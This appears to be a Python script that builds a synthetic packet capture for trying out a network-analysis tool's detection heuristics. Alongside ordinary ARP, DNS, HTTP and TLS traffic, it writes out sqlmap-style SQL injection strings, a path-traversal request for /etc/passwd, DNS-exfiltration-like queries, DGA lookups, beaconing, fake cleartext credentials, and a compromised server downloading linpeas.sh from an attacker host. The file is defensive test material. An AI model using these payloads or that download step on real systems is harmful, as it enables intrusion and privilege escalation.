#!/usr/bin/env python3
"""Generate a small synthetic capture with mixed traffic for trying out
WireScope without needing a real, potentially sensitive, PCAP file.

Produces examples/sample_capture.pcap containing:
  - ARP request/reply
  - DNS queries + responses (A, AAAA, CNAME records; one NXDOMAIN)
  - A plaintext HTTP request + response
  - A TLS ClientHello with SNI, ALPN and enough fields for a JA3 fingerprint
  - A TCP three-way handshake plus a short burst of SYN-only packets
    (to exercise the "high SYN activity" heuristic)
  - ICMP echo request/reply
  - DNS TXT queries with long random-looking subdomains under one parent
    domain (to exercise the "possible DNS tunneling" heuristic)
  - A host opening a connection to the same server every ~30 seconds
    (to exercise the "possible beaconing" heuristic)
  - The server's TLS 1.3 ServerHello (JA3S and negotiated version)
  - Web-attack style HTTP requests from sqlmap and a python-requests script
  - A host getting NXDOMAIN for many random-looking names (possible DGA)
  - Cleartext logins: FTP USER/PASS and an HTTP form POST on port 8080
  - The attacked web server fetching a shell script from the attacker

examples/sample_iocs.txt contains IOCs that match this capture, including
its JA3 fingerprint, for trying out --ioc.
"""

from __future__ import annotations

import hashlib
import time
from pathlib import Path

from scapy.all import wrpcap
from scapy.layers.dns import DNS, DNSQR, DNSRR
from scapy.layers.inet import ICMP, IP, TCP, UDP
from scapy.layers.l2 import ARP, Ether

OUT_PATH = Path(__file__).parent / "sample_capture.pcap"


def build_packets() -> list:
    packets = []
    t = time.time() - 600

    def stamp(pkt, dt: float = 0.05):
        nonlocal t
        t += dt
        pkt.time = t
        return pkt

    client, server, gateway = "192.168.1.50", "93.184.216.34", "192.168.1.1"
    client_mac, gw_mac = "aa:bb:cc:00:00:01", "aa:bb:cc:00:00:fe"
    eth = Ether(src=client_mac, dst=gw_mac)

    # --- ARP: client asks who has the gateway, gateway replies ---
    packets.append(stamp(Ether(src=client_mac, dst="ff:ff:ff:ff:ff:ff") / ARP(op=1, psrc=client, pdst=gateway, hwsrc=client_mac)))
    packets.append(stamp(Ether(src=gw_mac, dst=client_mac) / ARP(op=2, psrc=gateway, pdst=client, hwsrc=gw_mac)))

    # --- DNS: A, AAAA, CNAME, and one NXDOMAIN ---
    dns_id = 1000
    for qname, qtype, answer in [
        ("example.com", "A", ("1.2.3.4", 1)),
        ("example.com", "AAAA", ("2001:db8::1", 28)),
        ("www.example.com", "CNAME", ("example.com", 5)),
    ]:
        dns_id += 1
        packets.append(
            stamp(
                eth / IP(src=client, dst="8.8.8.8")
                / UDP(sport=51000, dport=53)
                / DNS(id=dns_id, qr=0, qd=DNSQR(qname=qname, qtype=qtype))
            )
        )
        rdata, rtype = answer
        packets.append(
            stamp(
                eth / IP(src="8.8.8.8", dst=client)
                / UDP(sport=53, dport=51000)
                / DNS(
                    id=dns_id,
                    qr=1,
                    rcode=0,
                    qd=DNSQR(qname=qname, qtype=qtype),
                    an=DNSRR(rrname=qname, type=rtype, rdata=rdata, ttl=300),
                    ancount=1,
                )
            )
        )

    dns_id += 1
    packets.append(
        stamp(
            eth / IP(src=client, dst="8.8.8.8")
            / UDP(sport=51001, dport=53)
            / DNS(id=dns_id, qr=0, qd=DNSQR(qname="this-domain-does-not-exist.invalid", qtype="A"))
        )
    )
    packets.append(
        stamp(
            eth / IP(src="8.8.8.8", dst=client)
            / UDP(sport=53, dport=51001)
            / DNS(id=dns_id, qr=1, rcode=3, qd=DNSQR(qname="this-domain-does-not-exist.invalid", qtype="A"), ancount=0)
        )
    )

    # --- TCP handshake + plaintext HTTP request/response ---
    isn_c, isn_s = 1000, 5000
    packets.append(stamp(eth / IP(src=client, dst=server) / TCP(sport=52000, dport=80, flags="S", seq=isn_c)))
    packets.append(stamp(eth / IP(src=server, dst=client) / TCP(sport=80, dport=52000, flags="SA", seq=isn_s, ack=isn_c + 1)))
    packets.append(stamp(eth / IP(src=client, dst=server) / TCP(sport=52000, dport=80, flags="A", seq=isn_c + 1, ack=isn_s + 1)))

    http_request = (
        b"GET /login HTTP/1.1\r\n"
        b"Host: example.com\r\n"
        b"User-Agent: WireScope-Sample/1.0\r\n"
        b"\r\n"
    )
    packets.append(
        stamp(
            eth / IP(src=client, dst=server)
            / TCP(sport=52000, dport=80, flags="PA", seq=isn_c + 1, ack=isn_s + 1)
            / http_request
        )
    )
    http_response = (
        b"HTTP/1.1 200 OK\r\n"
        b"Content-Type: text/html\r\n"
        b"Server: nginx\r\n"
        b"\r\n"
        b"<html>ok</html>"
    )
    packets.append(
        stamp(
            eth / IP(src=server, dst=client)
            / TCP(sport=80, dport=52000, flags="PA", seq=isn_s + 1, ack=isn_c + 1 + len(http_request))
            / http_response
        )
    )
    packets.append(stamp(eth / IP(src=client, dst=server) / TCP(sport=52000, dport=80, flags="FA", seq=isn_c + 1 + len(http_request), ack=isn_s + 1 + len(http_response))))
    packets.append(stamp(eth / IP(src=server, dst=client) / TCP(sport=80, dport=52000, flags="FA", seq=isn_s + 1 + len(http_response), ack=isn_c + 2 + len(http_request))))

    # --- Hand-built TLS ClientHello: SNI, supported groups, EC point
    # formats and ALPN, so WireScope can compute a JA3 fingerprint ---
    def ext(ext_type: int, data: bytes) -> bytes:
        return ext_type.to_bytes(2, "big") + len(data).to_bytes(2, "big") + data

    sni_host = b"secure.example.net"
    server_name_entry = bytes([0x00]) + len(sni_host).to_bytes(2, "big") + sni_host
    sni_extension = ext(0x0000, len(server_name_entry).to_bytes(2, "big") + server_name_entry)
    groups = b"".join(g.to_bytes(2, "big") for g in (0x0A0A, 29, 23, 24))  # GREASE + x25519, P-256, P-384
    groups_extension = ext(0x000A, len(groups).to_bytes(2, "big") + groups)
    points_extension = ext(0x000B, bytes([1, 0]))
    alpn_list = bytes([2]) + b"h2" + bytes([8]) + b"http/1.1"
    alpn_extension = ext(0x0010, len(alpn_list).to_bytes(2, "big") + alpn_list)
    extensions = sni_extension + groups_extension + points_extension + alpn_extension
    ciphers = b"".join(c.to_bytes(2, "big") for c in (0x0A0A, 4865, 4866, 4867, 49195, 49199))
    client_hello_body = (
        bytes([0x03, 0x03])  # client version TLS 1.2
        + b"\x00" * 32  # random
        + bytes([0x00])  # session id length
        + len(ciphers).to_bytes(2, "big") + ciphers
        + bytes([0x01, 0x00])  # compression methods
        + len(extensions).to_bytes(2, "big")
        + extensions
    )
    handshake = bytes([0x01]) + len(client_hello_body).to_bytes(3, "big") + client_hello_body
    tls_record = bytes([0x16, 0x03, 0x01]) + len(handshake).to_bytes(2, "big") + handshake

    packets.append(stamp(eth / IP(src=client, dst=server) / TCP(sport=52500, dport=443, flags="S", seq=2000)))
    packets.append(stamp(eth / IP(src=server, dst=client) / TCP(sport=443, dport=52500, flags="SA", seq=6000, ack=2001)))
    packets.append(
        stamp(
            eth / IP(src=client, dst=server)
            / TCP(sport=52500, dport=443, flags="PA", seq=2001, ack=6001)
            / tls_record
        )
    )
    # ServerHello: TLS 1.3 via supported_versions, plus key_share
    sh_exts = ext(0x002B, (0x0304).to_bytes(2, "big")) + ext(0x0033, (29).to_bytes(2, "big") + (32).to_bytes(2, "big") + b"\x07" * 32)
    sh_body = (
        bytes([0x03, 0x03]) + b"\x01" * 32 + bytes([0x00])
        + (4865).to_bytes(2, "big") + bytes([0x00])
        + len(sh_exts).to_bytes(2, "big") + sh_exts
    )
    sh_handshake = bytes([0x02]) + len(sh_body).to_bytes(3, "big") + sh_body
    sh_record = bytes([0x16, 0x03, 0x03]) + len(sh_handshake).to_bytes(2, "big") + sh_handshake
    packets.append(
        stamp(
            Ether(src=gw_mac, dst=client_mac) / IP(src=server, dst=client)
            / TCP(sport=443, dport=52500, flags="PA", seq=6001, ack=2001 + len(tls_record))
            / sh_record
        )
    )

    # --- SYN-only burst to a range of ports, to exercise scanning heuristics ---
    scanner = "192.168.1.99"
    for port in range(2000, 2030):
        packets.append(stamp(eth / IP(src=scanner, dst=server) / TCP(sport=40000 + port, dport=port, flags="S", seq=port), dt=0.01))

    # --- ICMP echo request/reply ---
    packets.append(stamp(eth / IP(src=client, dst=gateway) / ICMP(type=8, code=0, id=1, seq=1) / b"ping"))
    packets.append(stamp(eth / IP(src=gateway, dst=client) / ICMP(type=0, code=0, id=1, seq=1) / b"ping"))

    # --- DNS TXT queries carrying hex-encoded "data" in the subdomain ---
    for i in range(30):
        chunk = hashlib.sha256(f"sample-chunk-{i}".encode()).hexdigest()[:48]
        qname = f"{chunk}.exfil-demo.invalid"
        dns_id += 1
        packets.append(
            stamp(
                eth / IP(src=client, dst="8.8.8.8")
                / UDP(sport=53000 + i, dport=53)
                / DNS(id=dns_id, qr=0, qd=DNSQR(qname=qname, qtype="TXT")),
                dt=0.2,
            )
        )

    # --- Web attacks of the kind seen in Apache access logs ---
    attacker, web = "192.168.1.66", "192.168.1.80"
    attacks = [
        ("sqlmap/1.8.2#stable (https://sqlmap.org)", "/item.php?id=1%27%20AND%201%3D1--%20-"),
        ("sqlmap/1.8.2#stable (https://sqlmap.org)", "/item.php?id=1%20UNION%20ALL%20SELECT%20NULL,NULL--%20-"),
        ("sqlmap/1.8.2#stable (https://sqlmap.org)", "/item.php?id=1%27%20AND%20SLEEP(5)--%20-"),
        ("python-requests/2.31.0", "/../../../../etc/passwd"),
        ("python-requests/2.31.0", "/wp-login.php"),
    ]
    for i, (ua, path) in enumerate(attacks):
        req = f"GET {path} HTTP/1.1\r\nHost: shop.lab.local\r\nUser-Agent: {ua}\r\nAccept: */*\r\n\r\n".encode()
        packets.append(stamp(eth / IP(src=attacker, dst=web) / TCP(sport=55000 + i, dport=80, flags="PA", seq=1, ack=1) / req, dt=0.3))

    # --- A host searching for its C2 domain: NXDOMAIN for random names ---
    infected = "192.168.1.88"
    for i in range(18):
        label = hashlib.sha1(f"dga-{i}".encode()).hexdigest()[:9]
        name = "".join(chr(ord("a") + int(c, 16) % 26) for c in label) + "qz" + ("com", "net", "org")[i % 3]
        qname = name[:-3] + "." + name[-3:]
        dns_id += 1
        packets.append(stamp(eth / IP(src=infected, dst="8.8.8.8") / UDP(sport=54000 + i, dport=53)
                             / DNS(id=dns_id, qr=0, qd=DNSQR(qname=qname, qtype="A")), dt=0.1))
        packets.append(stamp(eth / IP(src="8.8.8.8", dst=infected) / UDP(sport=53, dport=54000 + i)
                             / DNS(id=dns_id, qr=1, rcode=3, qd=DNSQR(qname=qname, qtype="A"), ancount=0), dt=0.02))

    # --- Cleartext logins (lab passwords, made up for this sample) ---
    ftp = "192.168.1.21"
    packets.append(stamp(eth / IP(src=client, dst=ftp) / TCP(sport=50021, dport=21, flags="PA", seq=1, ack=1) / b"USER backup\r\n", dt=0.4))
    packets.append(stamp(eth / IP(src=ftp, dst=client) / TCP(sport=21, dport=50021, flags="PA", seq=1, ack=14) / b"331 Password required\r\n"))
    packets.append(stamp(eth / IP(src=client, dst=ftp) / TCP(sport=50021, dport=21, flags="PA", seq=14, ack=24) / b"PASS Summer2026!\r\n"))
    body = b"username=ops&password=Adm1n%40Panel"
    login = (
        b"POST /login HTTP/1.1\r\nHost: panel.lab.local:8080\r\nUser-Agent: Mozilla/5.0\r\n"
        b"Content-Type: application/x-www-form-urlencoded\r\nContent-Length: " + str(len(body)).encode() + b"\r\n\r\n" + body
    )
    packets.append(stamp(eth / IP(src=client, dst=web) / TCP(sport=50080, dport=8080, flags="PA", seq=1, ack=1) / login, dt=0.4))

    # --- The attacked web server pulls a script from the attacker ---
    fetch = b"GET /linpeas.sh HTTP/1.1\r\nHost: 192.168.1.66:8000\r\nUser-Agent: Wget/1.21.2\r\n\r\n"
    served = (
        b"HTTP/1.0 200 OK\r\nServer: SimpleHTTP/0.6 Python/3.11.4\r\n"
        b"Content-Type: application/x-sh\r\nContent-Length: 0\r\n\r\n"
    )
    packets.append(stamp(eth / IP(src=web, dst=attacker) / TCP(sport=51000, dport=8000, flags="PA", seq=1, ack=1) / fetch, dt=0.4))
    packets.append(stamp(eth / IP(src=attacker, dst=web) / TCP(sport=8000, dport=51000, flags="PA", seq=1, ack=len(fetch) + 1) / served))

    # --- A host checking in with the same server every ~30 seconds ---
    implant, c2 = "192.168.1.77", "203.0.113.66"
    jitter = [0.4, -0.3, 0.2, -0.5, 0.1, 0.3, -0.2, 0.5, -0.1, 0.2, -0.4, 0.0]
    for i, j in enumerate(jitter):
        packets.append(
            stamp(
                eth / IP(src=implant, dst=c2) / TCP(sport=49200 + i, dport=8443, flags="S", seq=9000 + i),
                dt=30 + j,
            )
        )

    return packets


def main() -> None:
    packets = build_packets()
    wrpcap(str(OUT_PATH), packets)
    print(f"Wrote {len(packets)} packets to {OUT_PATH}")


if __name__ == "__main__":
    main()
